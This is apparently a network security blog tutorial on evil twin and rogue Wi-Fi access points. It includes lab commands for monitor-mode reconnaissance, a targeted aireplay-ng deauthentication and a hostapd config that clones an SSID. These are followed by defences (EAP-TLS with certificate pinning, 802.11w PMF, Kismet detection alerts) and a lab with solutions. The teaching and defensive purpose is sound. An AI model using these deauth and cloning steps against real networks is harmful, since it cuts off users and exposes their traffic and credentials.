---
title: "Evil twin and rogue AP: attacking and detecting fake Wi-Fi access points"
description: "How a cloned access point with the same SSID steals clients, why deauthentication works without PMF, and how 802.11w, EAP-TLS with certificate validation and a WIDS reduce the risk."
slug: "evil-twin-rogue-ap-detection"
date: 2026-12-04T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Packet Analysis
keywords:
    - evil twin
    - rogue AP
    - deauthentication
    - 802.11w
    - PMF
    - WIDS
    - Kismet
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 5216 — The EAP-TLS Authentication Protocol"
    description: "Mutual authentication with certificates, the defence that makes a cloned AP useless."
    website: https://www.rfc-editor.org/rfc/rfc5216
  - title: "hostapd — documentazione ufficiale"
    description: "The access point and 802.1X authenticator daemon used in the lab, with the ieee80211w options."
    website: https://w1.fi/hostapd/
  - title: "Kismet — documentazione"
    description: "Passive wireless sniffer and WIDS to spot unauthorised APs and anomalies."
    website: https://www.kismetwireless.net/docs/
  - title: "Aircrack-ng — deauthentication"
    description: "Official description of the deauthentication frame and its use in a lab."
    website: https://www.aircrack-ng.org/doku.php?id=deauthentication
---

## Why it matters

On Wi-Fi the client picks a network by reading a **name**, the SSID, and the strongest signal among the APs announcing it. Neither proves who the access point really is. A laptop in a waiting room that reconnects to "CaffeCentrale" does so because it has already saved that name, not because it has checked anything.

An **evil twin** exploits this: an AP controlled by the attacker, with the same SSID (and often the same BSSID), a stronger signal and maybe a captive portal asking for the password. A **rogue AP** is a different but related case: an unauthorised AP plugged into the corporate network, for example a router brought in by an employee, which opens a side door into the LAN. Both get around the wired perimeter we built with [802.1X and NAC]({{< relref "post/nac-8021x" >}}) and [WPA3]({{< relref "post/wpa3-wifi-security" >}}).

## How it works

A roaming client chooses among several APs with the same SSID based on RSSI. With a logarithmic path loss model the power received at distance $d$ is

$$P_r(d) = P_0 - 10\,n\,\log_{10}\!\left(\frac{d}{d_0}\right)$$

where $P_0$ is the power at $d_0 = 1\,\text{m}$ and $n$ the attenuation exponent (2 in free space, 3–4 indoors). If the attacker transmits at $+10\,\text{dB}$ relative to the legitimate AP, at equal distance they always win. On top of that, 802.11 management frames (deauthentication, disassociation) are in cleartext and **unauthenticated** without 802.11w: anyone can forge them with the AP's MAC.

```mermaid
sequenceDiagram
    participant C as Client
    participant L as Legitimate AP (ch 6)
    participant E as Evil twin (ch 11)
    C->>L: Associated, normal traffic
    E-->>C: Forged deauth (src = L's BSSID)
    C->>C: Loses the connection, scans
    C->>E: Probe request / Association (same SSID, higher RSSI)
    E-->>C: Association response
    C->>E: Traffic, DHCP, DNS, HTTP
    Note over E: The attacker acts as gateway and sees/modifies the traffic
```

## The attack

In the lab (your own network and devices, never someone else's) the attacker uses a card in monitor mode to forge the deauths and `hostapd` for the clone.

```bash
# 1. monitor mode and reconnaissance
sudo ip link set wlan1 down && sudo iw wlan1 set monitor control
sudo ip link set wlan1 up
sudo airodump-ng wlan1                    # find SSID, BSSID, channel

# 2. targeted deauth against a client (lab)
sudo aireplay-ng --deauth 10 -a AA:BB:CC:00:11:22 -c DE:AD:BE:EF:00:01 wlan1

# 3. clone on another channel
cat > evil.conf <<'CONF'
interface=wlan2
ssid=CaffeCentrale
channel=11
hw_mode=g
wpa=2
wpa_passphrase=password-qualsiasi
CONF
sudo hostapd evil.conf
```

With a **WPA2-Personal** network the clone does not know the real PSK, but it can still capture the partial handshake (messages 1 and 2 of the 4-way handshake) for an offline attack. With an **open** network or a captive portal the client transmits with no protection at all. The real weak spot is **WPA2/WPA3-Enterprise** networks where the client does not validate the RADIUS certificate: it accepts any server and hands the credentials to the clone (crackable PEAP/MSCHAPv2).

## The defence

Three levels, from most effective to weakest.

**1. Mutual authentication.** With EAP-TLS ([RFC 5216](https://www.rfc-editor.org/rfc/rfc5216)) the client verifies the server's certificate and the server the client's: a cloned AP, which does not talk to the real RADIUS, cannot complete the handshake. On the client (`wpa_supplicant` example) validation must be **mandatory**:

```ini {hl_lines=[6,7,8]}
network={
    ssid="CorpWiFi"
    key_mgmt=WPA-EAP
    eap=TLS
    identity="laptop-042"
    ca_cert="/etc/ssl/corp-radius-ca.pem"
    domain_suffix_match="radius.corp.example"
    client_cert="/etc/ssl/laptop-042.pem"
    private_key="/etc/ssl/laptop-042.key"
    ieee80211w=2
}
```

**2. Protected Management Frames (802.11w).** With `ieee80211w=2` (mandatory) deauths and disassociations are authenticated: forged frames are discarded. On the AP side:

```ini {hl_lines=[6,7]}
interface=wlan0
ssid=CorpWiFi
wpa=2
rsn_pairwise=CCMP
wpa_key_mgmt=WPA-EAP-SHA256
ieee80211w=2
group_mgmt_cipher=AES-128-CMAC
ieee8021x=1
auth_server_addr=10.0.0.10
auth_server_port=1812
auth_server_shared_secret=CAMBIAMI
```

**3. Detection (WIDS).** A passive sensor such as Kismet flags corporate SSIDs seen with a BSSID not on the whitelist, or the same BSSID with a different channel and vendor, and deauth spikes:

```bash
kismet -c wlan1
# typical alerts: DEAUTHFLOOD, BSSTIMESTAMP, APSPOOF
```

Against wired rogue APs you also need the port: 802.1X on access ports, port security and an inventory of authorised APs compared with what the sensors see.

## Lab

With two USB Wi-Fi cards and a test client (all yours), configure `hostapd` as AP "CorpWiFi" with `ieee80211w=0`, then start a second AP with the same SSID.

1. Forge a deauth with `aireplay-ng`: does the client reconnect to the clone?
2. Reconfigure both with `ieee80211w=2` and repeat.
3. With Kismet running, which alert appears and why?

{{< rawhtml >}}
<details><summary>Solution</summary>

<p><strong>1.</strong> With PMF disabled the forged deauth is accepted: the client scans and associates with the AP with the higher RSSI, i.e. the clone (verifiable with <code>iw dev wlan0 link</code> and the BSSID shown).</p>
<p><strong>2.</strong> With <code>ieee80211w=2</code> the client discards deauths without a valid MIC: it stays associated with the legitimate AP. A clone <em>not</em> based on deauth remains possible, but with EAP-TLS and a pinned <code>ca_cert</code> the client rejects the fake RADIUS certificate anyway.</p>
<p><strong>3.</strong> Kismet reports <code>APSPOOF</code> (known SSID seen with an unexpected BSSID/channel) and, in step 1, <code>DEAUTHFLOOD</code>. The comparison with the whitelist is what tells a clone apart from a legitimate AP on the same SSID.</p>

</details>
{{< /rawhtml >}}

## Conclusion

Wi-Fi trusts the name and the signal: that is why a cloned AP works. The real defences are verifying the server's identity (EAP-TLS with a pinned CA), authenticating management frames (802.11w) and a sensor that compares what is in the air with what is authorised. None is enough on its own; together they close the door.

**Next in the series:** [TLS inspection]({{< relref "post/tls-inspection-forward-proxy" >}}) · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
